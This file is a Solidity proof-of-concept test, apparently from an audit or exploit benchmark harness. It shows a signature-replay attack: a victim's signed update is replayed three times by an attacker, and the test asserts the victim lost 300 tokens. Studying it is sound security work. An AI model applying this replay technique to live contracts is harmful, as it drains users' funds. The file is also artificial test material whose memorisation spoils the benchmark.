// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_268_L10_r1 is ExhibitHarness {
    address internal alice;
    address internal attacker;
    bytes32 internal projectId;
    bytes32 internal requestID;
    string internal constant SERVER = "app.crestal.network";

    function exploit() internal override {
        alice = vm.addr(0xA11CE);
        attacker = address(0xB0B);

        _setupPayment();
        _fundAlice();
        _createAgent();

        _victim(alice);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        uint256 beforeBal = mockToken.balanceOf(alice);
        _replayUpdate();
        uint256 afterBal = mockToken.balanceOf(alice);

        assertEq(beforeBal - afterBal, 300e18, "replay did not drain victim");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _fundAlice() private {
        mockToken.mint(alice, 10_000e18);
        vm.prank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createAgent() private {
        projectId = keccak256("proj-replay");
        string memory proposal = "proposal";
        string memory url = "server";

        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        requestID = blueprint.createAgentWithTokenWithSig(
            projectId, proposal, workerAddress, url, address(mockToken), sig
        );
    }

    function _replayUpdate() private {
        string memory cfg = "updatedConfig";
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, cfg, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.startPrank(attacker);
        for (uint256 i = 0; i < 3; i++) {
            blueprint.updateWorkerDeploymentConfigWithSig(
                address(mockToken), projectId, requestID, cfg, sig
            );
        }
        vm.stopPrank();
    }
}
